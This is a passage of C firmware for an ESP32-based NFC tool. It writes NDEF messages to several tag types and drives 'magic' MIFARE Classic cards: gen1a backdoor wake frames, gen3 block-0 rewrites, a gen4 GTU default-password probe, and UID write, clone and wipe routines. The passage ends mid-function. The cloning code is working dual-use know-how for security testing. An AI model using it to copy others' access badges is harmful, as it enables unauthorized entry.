    publish_status(s_wr.all_ok ? "ok" : "wr?");
    publish_readout(s_wr.message);
    ESP_LOGW(TAG, "NDEF WRITE DONE: %s (units=%d wrote=%d verified=%d)",
             s_wr.message, req_units, written, verified);
}

/* T2T (NTAG / Ultralight) NDEF page-write. Reads the CC (page 3) to size the tag; if there is no
 * CC, writes a conservative default one (NTAG213, 144 B) so a blank tag still becomes NDEF-readable.
 * Then page-writes the TLV image from page 4 with an optional read-back verify. */
static void ndef_write_t2t(void)
{
    uint8_t  rx[16]; uint16_t rcv = 0;
    uint16_t cap_bytes = 0;
    if (s_nfc->rfalT2TPollerRead(3, rx, sizeof rx, &rcv) == ERR_NONE && rcv >= 4 && rx[0] == 0xE1) {
        cap_bytes = (uint16_t)rx[2] * 8U;              /* CC byte 2 = memory size / 8 */
    } else {
        uint8_t cc[4] = { 0xE1, 0x10, 0x12, 0x00 };    /* NFC Forum magic, v1.0, 144 B, RW */
        s_nfc->rfalT2TPollerWrite(3, cc);
        cap_bytes = 0x12U * 8U;
    }

    uint8_t img[NOCSIF_NDEF_MSG_MAX + 8];
    size_t  imglen = ndef_tlv_image(s_ndef_msg, s_ndef_len, 4, img, sizeof img);
    if (imglen == 0) { ndef_err("Composed message too large.", "wr?"); return; }
    if (cap_bytes && imglen > cap_bytes) {
        char m[64];
        snprintf(m, sizeof m, "Message %u B > tag capacity %u B.", (unsigned)imglen, (unsigned)cap_bytes);
        ndef_err(m, "wr?");
        return;
    }

    int pages = (int)(imglen / 4);
    int written = 0, verified = 0;
    for (int p = 0; p < pages; p++) {
        uint8_t        page = (uint8_t)(4 + p);
        const uint8_t *src  = img + (size_t)p * 4U;
        if (s_nfc->rfalT2TPollerWrite(page, src) != ERR_NONE) {
            if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)page; }
            break;                                     /* stop at the first failure (likely tag end) */
        }
        written++;
        if (s_ndef_verify) {
            vTaskDelay(pdMS_TO_TICKS(3));
            uint8_t vb[16]; uint16_t vr = 0;
            if (s_nfc->rfalT2TPollerRead(page, vb, sizeof vb, &vr) == ERR_NONE && vr >= 4 &&
                memcmp(vb, src, 4) == 0) {
                verified++;
            } else if (s_wr.fail_block < 0) {
                s_wr.fail_block = (int8_t)page;
            }
        }
    }
    ndef_finish(pages, written, verified, s_ndef_len);
}

/* NFC-V (ISO15693 / Type-5) NDEF block-write. Requires an NDEF-formatted tag (a valid CC in block
 * 0); the TLV image is written in the blocks after the CC. A tag without a CC is reported rather
 * than reformatted, so an unrelated tag's layout is never guessed at. */
static void ndef_write_nfcv(const rfalNfcDevice *dev)
{
    const uint8_t *uid = dev->nfcid;
    uint8_t  rx[1 + NOCSIF_NFC_WR_BLOCK_MAX]; uint16_t rcv = 0;
    if (s_nfc->rfalNfcvPollerReadSingleBlock((uint8_t)RFAL_NFCV_REQ_FLAG_DEFAULT, uid, 0, rx, sizeof rx, &rcv) != ERR_NONE ||
        rcv < 2) {
        ndef_err("Could not read the NFC-V tag.", "wr?");
        return;
    }
    uint8_t bs = (uint8_t)(rcv - 1);
    if (bs != 4) {                                     /* 4-byte blocks keep the 4-byte CC a whole block */
        ndef_err("NFC-V block size unsupported for NDEF.", "wr?");
        return;
    }
    if (rx[1] != 0xE1) {                               /* block 0 = status byte + CC data; magic 0xE1 */
        ndef_err("NFC-V tag is not NDEF-formatted.", "wr?");
        return;
    }
    uint16_t cap_bytes   = (uint16_t)rx[3] * 8U;        /* CC MLEN (data area after the CC) */
    uint8_t  cc_blocks   = 1;                           /* the 4-byte CC is block 0; the TLV starts at block 1 */

    uint8_t img[NOCSIF_NDEF_MSG_MAX + 8];
    size_t  imglen = ndef_tlv_image(s_ndef_msg, s_ndef_len, bs, img, sizeof img);
    if (imglen == 0) { ndef_err("Composed message too large.", "wr?"); return; }
    if (cap_bytes && imglen > cap_bytes) {
        char m[64];
        snprintf(m, sizeof m, "Message %u B > tag capacity %u B.", (unsigned)imglen, (unsigned)cap_bytes);
        ndef_err(m, "wr?");
        return;
    }

    int blocks = (int)(imglen / bs);
    int written = 0, verified = 0;
    for (int i = 0; i < blocks; i++) {
        uint8_t        blk = (uint8_t)(cc_blocks + i);
        const uint8_t *src = img + (size_t)i * bs;
        if (s_nfc->rfalNfcvPollerWriteSingleBlock((uint8_t)RFAL_NFCV_REQ_FLAG_DEFAULT, uid, blk, src, bs) != ERR_NONE) {
            if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)blk; }
            break;
        }
        written++;
        if (s_ndef_verify) {
            vTaskDelay(pdMS_TO_TICKS(3));
            uint8_t vb[1 + NOCSIF_NFC_WR_BLOCK_MAX]; uint16_t vr = 0;
            if (s_nfc->rfalNfcvPollerReadSingleBlock((uint8_t)RFAL_NFCV_REQ_FLAG_DEFAULT, uid, blk, vb, sizeof vb, &vr) == ERR_NONE &&
                vr >= (uint16_t)(bs + 1) && memcmp(vb + 1, src, bs) == 0) {
                verified++;
            } else if (s_wr.fail_block < 0) {
                s_wr.fail_block = (int8_t)blk;
            }
        }
    }
    ndef_finish(blocks, written, verified, s_ndef_len);
}

/* UPDATE BINARY (00 D6 offHi offLo Lc <data>) over ISO-DEP. Returns the status word (0 on exchange
 * failure). `lc` <= 240 keeps the command within a comfortable frame. */
static uint16_t t4t_update_binary(uint16_t off, const uint8_t *data, uint8_t lc)
{
    uint8_t cmd[5 + 240]; uint16_t n = 0;
    if (lc > 240) { lc = 240; }
    cmd[n++] = 0x00; cmd[n++] = 0xD6; cmd[n++] = (uint8_t)(off >> 8); cmd[n++] = (uint8_t)(off & 0xFF);
    cmd[n++] = lc;
    if (lc) { memcpy(cmd + n, data, lc); n = (uint16_t)(n + lc); }
    uint8_t buf[16]; uint16_t rl = 0;
    if (nfc_xchg(cmd, n, buf, sizeof buf, &rl, RFAL_FWT_NONE) != ERR_NONE || rl < 2) { return 0; }
    return (uint16_t)((buf[rl - 2] << 8) | buf[rl - 1]);
}

/* WR19 — Type-4 (DESFire / NTAG424) NDEF write over ISO-DEP: SELECT the NDEF application, read the
 * CC to find the NDEF file + its write access, then UPDATE BINARY the message (NLEN zeroed first so
 * a partial write is never seen as valid, then set to the final length last). Mirrors t4t_ndef_read.
 * Fills s_wr + publishes; returns true if the NDEF application answered (even if read-only). */
static bool ndef_write_t4t(void)
{
    uint8_t rx[64]; uint16_t rl = 0, sw = 0;

    static const uint8_t NDEF_AID[] = { 0xD2,0x76,0x00,0x00,0x85,0x01,0x01 };
    if (emv_apdu(0x00, 0xA4, 0x04, 0x00, NDEF_AID, sizeof NDEF_AID, true, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        return false;
    }
    static const uint8_t CC_FID[] = { 0xE1, 0x03 };
    if (emv_apdu(0x00, 0xA4, 0x00, 0x0C, CC_FID, sizeof CC_FID, false, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        return false;
    }
    if (emv_read_binary(0, 0x0F, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000 || rl < 15) {
        return false;
    }
    uint16_t mlc     = (uint16_t)((rx[5] << 8) | rx[6]);
    uint16_t ndefFid = (uint16_t)((rx[9] << 8) | rx[10]);
    uint16_t maxNdef = (uint16_t)((rx[11] << 8) | rx[12]);
    uint8_t  waccess = rx[14];
    if (waccess != 0x00) { ndef_err("Type-4 tag is read-only.", "wr?"); return true; }
    if (mlc < 2 || mlc > 240) { mlc = 240; }
    if (maxNdef && (uint16_t)(s_ndef_len + 2) > maxNdef) {
        char m[64];
        snprintf(m, sizeof m, "Message %u B > NDEF file %u B.", (unsigned)(s_ndef_len + 2), (unsigned)maxNdef);
        ndef_err(m, "wr?");
        return true;
    }
    uint8_t fid[2] = { (uint8_t)(ndefFid >> 8), (uint8_t)(ndefFid & 0xFFu) };
    if (emv_apdu(0x00, 0xA4, 0x00, 0x0C, fid, sizeof fid, false, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        ndef_err("Could not open the NDEF file.", "wr?");
        return true;
    }
    uint8_t zero[2] = { 0x00, 0x00 };
    if (t4t_update_binary(0, zero, 2) != 0x9000) { ndef_finish(1, 0, 0, s_ndef_len); return true; }

    uint16_t off = 2, done = 0;
    while (done < s_ndef_len) {
        uint16_t want = (uint16_t)((s_ndef_len - done) < mlc ? (s_ndef_len - done) : mlc);
        if (t4t_update_binary(off, s_ndef_msg + done, (uint8_t)want) != 0x9000) { break; }
        done = (uint16_t)(done + want);
        off  = (uint16_t)(off + want);
    }
    bool full = (done == s_ndef_len);
    uint8_t nl[2] = { (uint8_t)(s_ndef_len >> 8), (uint8_t)(s_ndef_len & 0xFF) };
    if (full) { full = (t4t_update_binary(0, nl, 2) == 0x9000); }

    int verified = 0;
    if (full && s_ndef_verify) {
        if (emv_read_binary(0, 2, rx, sizeof rx, &rl, &sw) == ERR_NONE && sw == 0x9000 && rl >= 2 &&
            rx[0] == nl[0] && rx[1] == nl[1]) {
            verified = 1;                              /* length read back; message body re-read is skipped (chunked) */
        }
    }
    ndef_finish(1, full ? 1 : 0, verified, s_ndef_len);
    return true;
}

/* Dispatch a freshly-activated device to the right NDEF writer. A specific requested family is
 * enforced; FAM_NONE accepts whatever writable tag is present. */
static void ndef_write_activated(const rfalNfcDevice *dev)
{
    s_wr.present = true;
    uint8_t ul = dev->nfcidLen; if (ul > NOCSIF_NFC_UID_MAX) { ul = NOCSIF_NFC_UID_MAX; }
    if (dev->nfcid != NULL) { memcpy(s_wr.uid, dev->nfcid, ul); }
    s_wr.uid_len = ul;

    if (dev->type == RFAL_NFC_LISTEN_TYPE_NFCA) {
        if (s_ndef_family == NOCSIF_NFC_FAM_V) { ndef_err("Target is NFC-A, not NFC-V.", "wr?"); return; }
        uint8_t sak = dev->dev.nfca.selRes.sak;
        if (sak & 0x08U) { ndef_err("MIFARE Classic can't hold an NDEF message this way.", "wr?"); return; }
        if (sak & 0x20U) {                             /* ISO-DEP / Type-4 (WR19) */
            if (!ndef_write_t4t()) { ndef_err("Tag has no NDEF application.", "wr?"); }
            return;
        }
        ndef_write_t2t();
    } else if (dev->type == RFAL_NFC_LISTEN_TYPE_NFCV) {
        if (s_ndef_family == NOCSIF_NFC_FAM_A) { ndef_err("Target is NFC-V, not NFC-A.", "wr?"); return; }
        ndef_write_nfcv(dev);
    } else {
        ndef_err("NDEF write unsupported for this tag family.", "wr?");
    }
}

/* Consume one staged NDEF compose-write (nocsif_nfc_ndef_write -> s_ndef_req). */
static void do_ndef(void)
{
    s_ndef_req = false;

    memset(&s_wr, 0, sizeof s_wr);
    s_wr.fail_block = -1;
    s_wr_state      = (int)NOCSIF_NFC_WR_BUSY;
    publish_status("ndef");
    publish_readout("Writing NDEF\xE2\x80\xA6 hold the tag still.");

    if (s_ndef_msg == NULL || s_ndef_len == 0) {
        ndef_err("No NDEF message staged.", "wr?");
        return;
    }
    if (!nocsif_sdcard_lock(1500)) {
        ndef_err("SPI bus busy \xE2\x80\x94 try again.", "busy");
        return;
    }
    if (!s_brought_up) { bring_up(); }
    if (!s_brought_up) {
        ndef_err("NFC bring-up failed.", "wr?");
        nocsif_sdcard_unlock();
        return;
    }

    rfalNfcDiscoverParam disc;
    memset(&disc, 0, sizeof disc);
    disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
    disc.techs2Find    = RFAL_NFC_POLL_TECH_A | RFAL_NFC_POLL_TECH_V;
    disc.totalDuration = NFC_DISCOVER_MS;
    disc.devLimit      = 1;
    disc.notifyCb      = NULL;

    if (s_nfc->rfalNfcDiscover(&disc) != ERR_NONE) {
        ndef_err("RF discover failed.", "wr?");
        nocsif_sdcard_unlock();
        return;
    }

    bool     handled  = false;
    uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)NFC_DISCOVER_MS + 200U);
    while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
        s_nfc->rfalNfcWorker();
        if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
            rfalNfcDevice *dev = NULL;
            if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                ndef_write_activated(dev);
                handled = true;
            }
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(2));
    }

    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 8; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }

    if (!handled && s_wr_state == (int)NOCSIF_NFC_WR_BUSY) {
        ndef_err("No writable tag in field. Hold it still and retry.", "none");
    }

    nocsif_sdcard_unlock();
}

/* ====================================================================================
 * RD23 / WR9 / WR10 / WR11 — magic (UID-changeable) tag detect + UID write / clone / wipe.
 *
 * Magic tags are blank reprogrammable cards whose normally read-only manufacturer block (block 0)
 * can be rewritten, letting a read or saved dump be copied onto them (authorized testing of the
 * operator's own credentials). Classes driven here, each by its own public command set:
 *   - gen1a   : a backdoor wake (0x40/0x43) unlocks un-authenticated block R/W.
 *   - gen2    : block 0 is writable after an ordinary CRYPTO1 sector-0 auth.
 *   - gen3    : a plain NFC-A "APDU" (90F0CCCC10 + 16B) rewrites block 0 directly, no backdoor
 *               wake — plus an optional, caller-only, irreversible UID lock (90FD111100).
 *   - gen4 GDM: a CRYPTO1 "magic auth" (command 0x80 / block 0x00, key 000000000000, in place of
 *               the normal 0x60/0x61 <sector>) opens the same backdoor a sector auth would, then
 *               the ordinary encrypted WRITE/READ drive block 0 (and, sector by sector, the rest of
 *               the card). The class's own extended config/hidden-block commands (0xE0/0xE1 read/
 *               write config, 0x38/0xA8 read/write hidden block) need a raw encrypted-command
 *               primitive the shared RfalMf1Class engine doesn't expose (readBlock/writeBlock hard-
 *               code 0x30/0xA0) — out of scope here, left to the desktop tools like gen4 GTU.
 *   - super   : (the password-less "Gen2" Super variant) a 5-command raw knock (30 F3/2A/BD/EF/01),
 *               then the new UID sent one byte per "30 <byte>" command (always 7, zero-padded for a
 *               4-byte UID), then a HLTA (50 00) that — unlike a compliant tag — answers and commits
 *               the write. One-time: there is no unlock/relock pair to drive, just this single pass.
 * Everything runs on the NFC worker under the SD lock, like do_read / do_write; the write ops reuse
 * the write-engine result (s_wr / s_wr_state).
 * ==================================================================================== */

/* A factory-blank MIFARE Classic image, used by the Wipe/revert op (WR11). Block 0 is a well-formed
 * 4-byte-UID manufacturer block; data blocks are zeroed; sector trailers carry the transport key +
 * default access bits so the reverted card reads back as a plain blank Classic. */
static const uint8_t MAGIC_BLANK_B0[16] =
    { 0x11, 0x22, 0x33, 0x44, 0x44, 0x08, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
static const uint8_t MAGIC_BLANK_TRAILER[16] =
    { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x07, 0x80, 0x69, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };

/* True when `blk` is a Classic sector trailer (last block of its sector), standard 1K/4K layout:
 * sectors 0..31 are 4 blocks, sectors 32..39 are 16 blocks. */
static bool magic_is_trailer(uint16_t blk)
{
    if (blk < 128U) { return (blk % 4U) == 3U; }
    return ((blk - 128U) % 16U) == 15U;
}

/* Low-level NFC-A transceive with an explicit TX bit length + flags, for the magic backdoor frames
 * the high-level data-exchange API can't send (a 7-bit wake, a no-CRC/no-parity ACK read). Drives
 * the reader's own transceive state machine to completion. rxBits (optional) returns the RX length
 * in BITS; rxBytes returns the rounded byte count. Assumes the field is on + NFC-A poll mode set. */
static ReturnCode magic_raw_xchg(uint8_t *tx, uint16_t txBits, uint8_t *rx, uint16_t rxCap,
                                 uint16_t *rxBytes, uint16_t *rxBits, uint32_t flags, uint32_t fwtMs)
{
    rfalTransceiveContext ctx;
    uint16_t rcvd = 0;
    ctx.txBuf     = tx;
    ctx.txBufLen  = txBits;                               /* BITS (sub-byte allowed) */
    ctx.rxBuf     = rx;
    ctx.rxBufLen  = (uint16_t)rfalConvBytesToBits(rxCap);
    ctx.rxRcvdLen = &rcvd;
    ctx.flags     = flags;
    ctx.fwt       = rfalConvMsTo1fc(fwtMs);
    ReturnCode e = s_reader->rfalStartTransceive(&ctx);
    if (e != ERR_NONE) { if (rxBytes) *rxBytes = 0; if (rxBits) *rxBits = 0; return e; }
    uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS(fwtMs + 30U);
    do {
        s_reader->rfalWorker();
        e = s_reader->rfalGetTransceiveStatus();
    } while (e == ERR_BUSY && (int32_t)(xTaskGetTickCount() - deadline) < 0);
    if (rxBits)  { *rxBits  = rcvd; }
    if (rxBytes) { *rxBytes = (uint16_t)rfalConvBitsToBytes(rcvd); }
    return e;
}

/* Open the gen1a backdoor: field reset -> NFC-A poll -> 7-bit 0x40 wake (expect 4-bit 0x0A ACK) ->
 * 0x43 confirm (expect 0x0A). Leaves the card in the state where blocks read/write without a key.
 * Returns true only if BOTH steps ACKed (i.e. this really is a gen1a-class tag). */
static bool gen1a_backdoor_open(void)
{
    if (s_reader == NULL || s_nfc == NULL) { return false; }
    s_reader->rfalFieldOff();
    vTaskDelay(pdMS_TO_TICKS(6));                         /* >= t_field_off so the card fully powers down */
    s_nfc->rfalNfcaPollerInitialize();                   /* set NFC-A poll mode BEFORE the field comes on */
    if (s_reader->rfalFieldOnAndStartGT() != ERR_NONE) { return false; }   /* field on + TX enabled + GT */
    vTaskDelay(pdMS_TO_TICKS(2));

    uint8_t  cmd, rx[8]; uint16_t rb = 0, rbits = 0;
    const uint32_t ackFlags = (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_KEEP | (uint32_t)RFAL_TXRX_FLAGS_PAR_RX_KEEP |
                              (uint32_t)RFAL_TXRX_FLAGS_AGC_ON;

    /* wake: 7 bits, no parity, no CRC */
    cmd = 0x40;
    if (magic_raw_xchg(&cmd, 7, rx, sizeof rx,  &rb, &rbits,
                       ackFlags | (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_MANUAL | (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_NONE,
                       20) != ERR_NONE) { return false; }
    if (rbits < 4 || (rx[0] & 0x0FU) != 0x0AU) { return false; }

    /* confirm: full byte, auto parity + CRC */
    cmd = 0x43;
    if (magic_raw_xchg(&cmd, 8, rx, sizeof rx, &rb, &rbits,
                       ackFlags | (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_AUTO | (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_AUTO,
                       20) != ERR_NONE) { return false; }
    if (rbits < 4 || (rx[0] & 0x0FU) != 0x0AU) { return false; }
    return true;
}

/* gen1a backdoor block read (0x30 blk + CRC -> 16 data). Backdoor must be open. */
static bool gen1a_read_block(uint8_t blk, uint8_t out[16])
{
    uint8_t tx[2] = { 0x30, blk };
    uint8_t rx[18]; uint16_t rb = 0;
    const uint32_t f = (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_AUTO | (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_REMV |
                       (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_AUTO | (uint32_t)RFAL_TXRX_FLAGS_PAR_RX_REMV |
                       (uint32_t)RFAL_TXRX_FLAGS_AGC_ON;
    if (magic_raw_xchg(tx, 16, rx, sizeof rx, &rb, NULL, f, 40) != ERR_NONE || rb < 16) { return false; }
    memcpy(out, rx, 16);
    return true;
}

/* gen1a backdoor block write: 0xA0 blk (+CRC) -> 0x0A, then the 16 data bytes (+CRC) -> 0x0A.
 * Backdoor must be open; ignores access bits (writes any block incl. 0 / trailers). */
static bool gen1a_write_block(uint8_t blk, const uint8_t data[16])
{
    uint8_t rx[8]; uint16_t rb = 0, rbits = 0;
    const uint32_t f = (uint32_t)RFAL_TXRX_FLAGS_CRC_TX_AUTO | (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_KEEP |
                       (uint32_t)RFAL_TXRX_FLAGS_PAR_TX_AUTO | (uint32_t)RFAL_TXRX_FLAGS_PAR_RX_KEEP |
                       (uint32_t)RFAL_TXRX_FLAGS_AGC_ON;
    uint8_t cmd[2] = { 0xA0, blk };
    if (magic_raw_xchg(cmd, 16, rx, sizeof rx, &rb, &rbits, f, 40) != ERR_NONE) { return false; }
    if (rbits < 4 || (rx[0] & 0x0FU) != 0x0AU) { return false; }
    uint8_t buf[16]; memcpy(buf, data, 16);
    if (magic_raw_xchg(buf, 128, rx, sizeof rx, &rb, &rbits, f, 40) != ERR_NONE) { return false; }
    if (rbits < 4 || (rx[0] & 0x0FU) != 0x0AU) { return false; }
    return true;
}

/* RD23 inline badge: try the gen1a backdoor at the end of a Classic read; on success, mark the tag.
 * Leaves the field off (read_one's deactivate handles the rest). Non-destructive on a normal card. */
static void magic_autodetect_gen1a(nocsif_nfc_info_t *in)
{
    if (s_reader == NULL || s_nfc == NULL) { return; }
    if (gen1a_backdoor_open()) {
        in->magic_class = (uint8_t)NOCSIF_NFC_MAGIC_GEN1A;
        ESP_LOGW(TAG, "  magic: gen1a backdoor opened — UID-changeable tag");
    }
    s_reader->rfalFieldOff();
}

/* Fill m->name / m->detail / m->uid_writable from m->cls (plain, device-class-neutral wording). */
static void magic_describe(nocsif_nfc_magic_t *m)
{
    switch (m->cls) {
    case NOCSIF_NFC_MAGIC_GEN1A:
        snprintf(m->name, sizeof m->name, "gen1a");
        snprintf(m->detail, sizeof m->detail, "Backdoor magic \xC2\xB7 block 0 writable (no key)");
        m->uid_writable = true;  break;
    case NOCSIF_NFC_MAGIC_GEN2:
        snprintf(m->name, sizeof m->name, "gen2");
        snprintf(m->detail, sizeof m->detail, "CUID / FUID \xC2\xB7 block 0 writable after auth");
        m->uid_writable = true;  break;
    case NOCSIF_NFC_MAGIC_GEN3:
        snprintf(m->name, sizeof m->name, "gen3");
        snprintf(m->detail, sizeof m->detail, "APDU UID write \xC2\xB7 block 0 writable (no key)");
        m->uid_writable = true;  break;
    case NOCSIF_NFC_MAGIC_GEN4_GTU:
        snprintf(m->name, sizeof m->name, "gen4 GTU");
        snprintf(m->detail, sizeof m->detail, "gen4 GTU shadow \xC2\xB7 config via desktop tool");
        m->uid_writable = false; break;
    case NOCSIF_NFC_MAGIC_GEN4_GDM:
        snprintf(m->name, sizeof m->name, "gen4 GDM");
        snprintf(m->detail, sizeof m->detail, "gen4 GDM magic-auth \xC2\xB7 block 0 writable");
        m->uid_writable = true;  break;
    case NOCSIF_NFC_MAGIC_SUPER:
        snprintf(m->name, sizeof m->name, "super");
        snprintf(m->detail, sizeof m->detail, "Super UID \xC2\xB7 one-time write (no key)");
        m->uid_writable = true;  break;
    case NOCSIF_NFC_MAGIC_UNKNOWN:
        snprintf(m->name, sizeof m->name, "magic?");
        snprintf(m->detail, sizeof m->detail, "Answered a magic probe \xC2\xB7 class unclear");
        m->uid_writable = false; break;
    default:
        m->cls = NOCSIF_NFC_MAGIC_NONE;
        snprintf(m->name, sizeof m->name, "none");
        snprintf(m->detail, sizeof m->detail, "No backdoor magic \xC2\xB7 gen2 confirms on a test write");
        m->uid_writable = false; break;
    }
}

/* gen4 GTU "hello": while the tag is activated, read its config block with the default password
 * (CF 00000000 C6). A gen4 GTU answers with its ~30-byte configuration; anything else NAKs/timeouts.
 * Uses the high-level exchange (adds CRC), so the tag must be ISO14443-3A activated. */
static bool gen4_gtu_hello(void)
{
    uint8_t tx[6] = { 0xCF, 0x00, 0x00, 0x00, 0x00, 0xC6 };
    uint8_t rx[64]; uint16_t rb = 0;
    if (nfc_xchg(tx, sizeof tx, rx, sizeof rx, &rb, RFAL_FWT_NONE) != ERR_NONE) { return false; }
    return rb >= 16;   /* a real gen4 config dump is long; a plain card never answers CF */
}

/* Non-destructive magic-class probe on the NFC-A tag in the field. gen1a is confirmed by the
 * backdoor wake; gen4 GTU by its default-password config read; the rest are not distinguishable
 * without a test write, so they report NONE ("gen2 confirms on a test write"). Fills s_magic. */
static void do_magic_probe(void)
{
    s_magic_probe_req = false;
    nocsif_nfc_magic_t *m = &s_magic[s_magic_i ^ 1];
    memset(m, 0, sizeof *m);
    m->present = true;
    m->cls     = NOCSIF_NFC_MAGIC_NONE;
    s_magic_state = (int)NOCSIF_NFC_MAGIC_BUSY;

    publish_status("magic");
    publish_readout("Checking for a magic tag\xE2\x80\xA6");

    if (!nocsif_sdcard_lock(1500)) {
        s_magic_state = (int)NOCSIF_NFC_MAGIC_ERROR;
        publish_readout("SPI bus busy — try again.");
        return;
    }
    if (!s_brought_up) { bring_up(); }
    if (!s_brought_up) {
        s_magic_state = (int)NOCSIF_NFC_MAGIC_ERROR;
        nocsif_sdcard_unlock();
        return;
    }

    /* 1) gen1a backdoor — field reset + 7-bit wake. If it opens, read block 0 for the UID bytes. */
    if (gen1a_backdoor_open()) {
        m->cls = NOCSIF_NFC_MAGIC_GEN1A;
        uint8_t b0[16];
        if (gen1a_read_block(0, b0)) { memcpy(m->uid, b0, 4); m->uid_len = 4; }
        s_reader->rfalFieldOff();
    } else {
        /* 2) Not gen1a — do a normal NFC-A activation to grab the UID + try the gen4 GTU hello. */
        rfalNfcDiscoverParam disc;
        memset(&disc, 0, sizeof disc);
        disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
        disc.techs2Find    = RFAL_NFC_POLL_TECH_A;
        disc.totalDuration = NFC_DISCOVER_MS;
        disc.devLimit      = 1;
        if (s_nfc->rfalNfcDiscover(&disc) == ERR_NONE) {
            uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)NFC_DISCOVER_MS + 200U);
            while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
                s_nfc->rfalNfcWorker();
                if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
                    rfalNfcDevice *dev = NULL;
                    if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                        uint8_t ul = dev->nfcidLen; if (ul > NOCSIF_NFC_UID_MAX) { ul = NOCSIF_NFC_UID_MAX; }
                        if (dev->nfcid != NULL) { memcpy(m->uid, dev->nfcid, ul); }
                        m->uid_len = ul;
                        if (gen4_gtu_hello()) { m->cls = NOCSIF_NFC_MAGIC_GEN4_GTU; }
                    }
                    break;
                }
                vTaskDelay(pdMS_TO_TICKS(2));
            }
        }
        s_nfc->rfalNfcDeactivate(false);
        for (int i = 0; i < 8; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }
    }

    magic_describe(m);
    magic_commit();
    s_magic_state = (int)NOCSIF_NFC_MAGIC_DONE;
    publish_status(m->cls == NOCSIF_NFC_MAGIC_NONE ? "none" : m->name);
    publish_readout(m->detail);
    ESP_LOGW(TAG, "MAGIC PROBE: %s (%s)", m->name, m->detail);

    nocsif_sdcard_unlock();
}

/* Decide the 16 bytes to write at block `b` for the staged op. Returns false to skip the block. */
static bool magic_block_for(uint16_t b, uint8_t out[16])
{
    switch ((nocsif_nfc_magic_op_t)s_magic_op) {
    case NOCSIF_NFC_MAGIC_OP_UID:
        if (b != 0 || s_magic_src == NULL) { return false; }
        memcpy(out, s_magic_src, 16);
        out[4] = (uint8_t)(out[0] ^ out[1] ^ out[2] ^ out[3]);   /* keep a valid 4-byte-UID BCC */
        return true;
    case NOCSIF_NFC_MAGIC_OP_CLONE:
        if (s_magic_src == NULL || (size_t)(b + 1) * 16U > s_magic_src_cap || b >= s_magic_n) { return false; }
        memcpy(out, s_magic_src + (size_t)b * 16U, 16);
        return true;
    case NOCSIF_NFC_MAGIC_OP_WIPE:
    default:
        if (b == 0)                 { memcpy(out, MAGIC_BLANK_B0, 16); }
        else if (magic_is_trailer(b)) { memcpy(out, MAGIC_BLANK_TRAILER, 16); }
        else                        { memset(out, 0, 16); }
        return true;
    }
}

/* ---- gen3 (APDU) write + optional lock --------------------------------------------------------
 * No backdoor wake: these two commands ride a perfectly ordinary NFC-A activation (same discovery/
 * select the gen2 path already does), so they just need the high-level exchange (nfc_xchg adds CRC,
 * same helper gen4_gtu_hello above uses). The public notes don't give a status word to check, so
 * success here just means the card answered inside the frame-wait time. */
static bool gen3_write_block0(const uint8_t data[16])
{
    uint8_t tx[5 + 16] = { 0x90, 0xF0, 0xCC, 0xCC, 0x10 };
    memcpy(tx + 5, data, 16);
    uint8_t rx[16]; uint16_t rb = 0;
    ReturnCode e = nfc_xchg(tx, sizeof tx, rx, sizeof rx, &rb, RFAL_FWT_NONE);
    ESP_LOGW(TAG, "  gen3 WRITE block0 -> %d (rx %u B: %02X %02X)", (int)e, rb,
             rb > 0 ? rx[0] : 0, rb > 1 ? rx[1] : 0);
    return e == ERR_NONE;
}

/* Permanently freeze the UID (irreversible — never called except by a dedicated, caller-only
 * request; see nocsif_nfc_request_magic_gen3_lock). */
static bool gen3_lock(void)
{
    uint8_t tx[5] = { 0x90, 0xFD, 0x11, 0x11, 0x00 };
    uint8_t rx[16]; uint16_t rb = 0;
    ReturnCode e = nfc_xchg(tx, sizeof tx, rx, sizeof rx, &rb, RFAL_FWT_NONE);
    ESP_LOGW(TAG, "  gen3 LOCK -> %d (rx %u B: %02X %02X)", (int)e, rb,
             rb > 0 ? rx[0] : 0, rb > 1 ? rx[1] : 0);
    return e == ERR_NONE;
}

/* Drive a gen3 (APDU) target: the backdoor command only ever rewrites block 0 (UID + BCC/SAK/ATQA
 * together) — there is no "write block N" variant — so this writes block 0 and ignores `count`
 * beyond it. Assumes the device is already activated (discovery done by the caller, like gen2). */
static void magic_write_gen3(uint16_t count)
{
    (void)count;
    uint8_t data[16];
    if (!magic_block_for(0, data)) {
        snprintf(s_wr.message, sizeof s_wr.message, "Nothing staged for a gen3 UID write.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        return;
    }
    s_wr.requested = 1;
